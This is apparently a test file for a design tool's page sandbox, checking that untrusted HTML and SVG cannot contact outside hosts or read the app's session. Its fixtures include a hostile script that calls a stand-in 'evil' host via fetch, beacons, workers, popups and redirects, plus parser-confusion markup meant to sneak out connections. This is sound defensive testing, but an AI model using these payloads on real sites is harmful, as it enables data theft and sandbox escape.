import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { join } from 'node:path';
import { test } from 'node:test';
import { add, calque, foreign, project } from '../helpers.ts';
import { alone, boxOf, open, outside, rest, wordsIn } from './helpers.ts';

/** Everything a page's script could try, to reach somebody else or the canvas. */
const attack = (evil: string, app: string) => `<!doctype html><title>x</title><body>
<img src="${evil}/img"><link rel="stylesheet" href="${evil}/css"><iframe src="${evil}/frame"></iframe>
<form id="f" action="${evil}/form"></form><p id="out">waiting</p><script>
const said = [];
const attempt = async (name, does) => { try { said.push(name + ':' + await does()); } catch { said.push(name + ':no'); } };
(async () => {
  await attempt('fetch', async () => (await fetch('${evil}/fetch')).status);
  await attempt('beacon', () => navigator.sendBeacon('${evil}/beacon', 'x') && 'sent');
  await attempt('app', async () => (await fetch('${app}/api/canvas')).status);
  await attempt('parent', () => parent.document.title);
  await attempt('key', () => parent.sessionStorage.getItem('calque'));
  await attempt('rtc', () => typeof RTCPeerConnection === 'undefined' ? 'no' : 'yes');
  await attempt('worker', () => { new Worker('${evil}/worker'); return 'made'; });
  await attempt('popup', () => window.open('${evil}/popup') ? 'yes' : 'no');
  const inner = document.createElement('iframe');
  inner.srcdoc = '<script>parent.postMessage("rtc " + typeof RTCPeerConnection, "*")<\\/script>';
  addEventListener('message', (e) => { if (String(e.data).startsWith('rtc')) said.push('inner:' + e.data); });
  document.body.append(inner);
  await attempt('form', () => { f.submit(); return 'tried'; });
  await attempt('top', () => { top.location = '${evil}/top'; return 'tried'; });
  localStorage.setItem('a', '1');
  setTimeout(() => {
    document.getElementById('out').textContent = 'done ' + said.join(' ');
    setTimeout(() => { location = '${evil}/away'; }, 1200);
  }, 500);
})();
</script>`;

test('a page with scripts reaches neither the outside nor the canvas', async (t) => {
  const evil = await outside(t);
  const design = await project();
  const { page, url } = await open(t, design);
  await add(design, { 'screens/a/index.html': attack(evil.url, url) });
  const out: string[] = [];
  // It goes away right after: what it said is read as soon as it is there.
  const end = Date.now() + 8000;
  while (!out.length && Date.now() < end) {
    for (const frame of page.frames()) {
      const text = await frame
        .locator('#out')
        .textContent({ timeout: 50 })
        .catch(() => '');
      if (text?.startsWith('done')) out.push(text);
    }
  }
  await rest(page, 1800);
  assert.deepEqual(evil.seen, []);
  assert.equal(page.url(), `${url}/`);
  assert.match(out[0] ?? 'the page never ran', /fetch:no .*app:no parent:no key:no rtc:no/);
  assert.ok(!out[0]?.includes('inner:'), out[0]);
});

test('in a folder from elsewhere scripts wait for the person', async (t) => {
  const evil = await outside(t);
  const design = await foreign({
    'screens/a/index.html': `<!doctype html><link rel="preconnect" href="${evil.url}">
      <meta http-equiv="refresh" content="1;url=${evil.url}/refresh"><p id="p">still</p>
      <script>p.textContent = 'ran'</script><img src="x" onerror="p.textContent = 'ran'">
      <iframe srcdoc="<script>parent.postMessage('ran', '*')</script>"></iframe>`,
    'drawings/b.svg': `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"
      onload="fetch('${evil.url}/svg')"><image href="${evil.url}/image"/></svg>`,
  });
  const { page } = await open(t, design);
  await wordsIn(page, 'screens/a').getByText('still').waitFor();
  await page.getByText('scripts in its pages are off').waitFor();
  await rest(page, 1500);
  assert.deepEqual(evil.seen, []);
  assert.equal(await page.locator('.frame').count(), 2);
});

test('a page with its scripts off does not even connect to anybody', async (t) => {
  const evil = await outside(t);
  const link = `<link rel="preconnect" href="${evil.url}">`;
  // Chromium holds these back by itself without a window: only WebKit puts the test to the test.
  if (process.env.BROWSER === 'webkit') {
    await alone(link);
    assert.notDeepEqual(evil.seen.splice(0), []);
  }
  const design = await foreign({
    'screens/a/index.html': `<!doctype html>${link}<p>plain</p>`,
    'screens/b/index.html': `<!doctype html><p>select</p><select>${link}</select>`,
    'screens/c/index.html': `<!doctype html><p title='shadowrootmode="'>freed</p><b title="'>${link}">x</b>`,
    'screens/d/index.html': '<!doctype html><p>framed</p><iframe sandbox src="../e/"></iframe>',
    'screens/e/index.html': `<!doctype html><p>noscript</p><noscript>${link}</noscript>`,
    'screens/g/index.html': `<!doctype html><p>long</p>
      <link a=" rel=stylesheet > ${' '.repeat(3000)}" rel=preconnect href="${evil.url}">`,
    'screens/f/index.html':
      '<!doctype html><p>drawing</p><iframe src="../../drawings/a.svg"></iframe>',
    'drawings/a.svg': `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9">
      <link xmlns="http://www.w3.org/1999/xhtml" rel="preconnect" href="${evil.url}"/></svg>`,
  });
  const { page } = await open(t, design);
  for (const [name, words] of Object.entries({
    a: 'plain',
    b: 'select',
    d: 'framed',
    f: 'drawing',
    g: 'long',
  })) {
    await wordsIn(page, `screens/${name}`).getByText(words).first().waitFor();
  }
  await rest(page, 1500);
  assert.deepEqual(evil.seen, []);
});

test('a click on a link in a page with its scripts off does not connect either', async (t) => {
  const evil = await outside(t);
  const all = 'style="position:fixed;inset:0;width:100%;height:100%;border:0"';
  const design = await foreign({
    'screens/a/index.html': `<!doctype html><a target="_blank" href="${evil.url}" ${all}>out</a>`,
    // Without scripts at all, Calque's own neither.
    'screens/b/index.html': `<!doctype html><p>framed</p><iframe sandbox src="../a/" ${all}></iframe>`,
  });
  const { page } = await open(t, design);
  for (const [path, words] of Object.entries({ 'screens/a': 'out', 'screens/b': 'framed' })) {
    await wordsIn(page, path).getByText(words).waitFor();
    const { x, y, width, height } = await boxOf(page, path);
    await page.mouse.dblclick(x + width / 2, y + height / 2);
    await page.getByText('Esc to leave').waitFor();
    await rest(page);
    await page.mouse.click(600, 400);
    await rest(page);
    assert.deepEqual(evil.seen, [], path);
    await page.reload();
  }
});

test('when the person allows them, they run', async (t) => {
  const design = await foreign({
    'screens/a/index.html': `<!doctype html><p id="p">still</p><script>p.textContent = 'ran'</script>`,
  });
  const { page } = await open(t, design);
  await wordsIn(page, 'screens/a').getByText('still').waitFor();
  await page.getByRole('button', { name: 'Run scripts' }).click();
  await wordsIn(page, 'screens/a').getByText('ran').waitFor();
  await page.getByText('scripts in its pages are off').waitFor({ state: 'hidden' });
});

test('look takes the picture of a page, and its browser reaches nobody', async (t) => {
  const evil = await outside(t);
  const design = await project({
    'screens/a/index.html': attack(evil.url, evil.url),
    'screens/a/screen.json': '{"size":"300x200"}',
    'screens/b/index.html': '<!doctype html><body style="margin:0;height:3000px;background:red">',
  });
  const first = await calque(design, ['look', 'a']);
  assert.equal(first.code, 0, first.err);
  const seen = await calque(design, ['look', 'b', '--size', 'phone,120x90', '--full']);
  assert.equal(seen.code, 0, seen.err);
  const png = await readFile(join(design, '.calque/looks/b-390x844.png'));
  assert.equal(png.toString('latin1', 1, 4), 'PNG');
  assert.deepEqual([png.readUInt32BE(16), png.readUInt32BE(20)], [390, 3000]);
  assert.deepEqual(evil.seen, []);
});
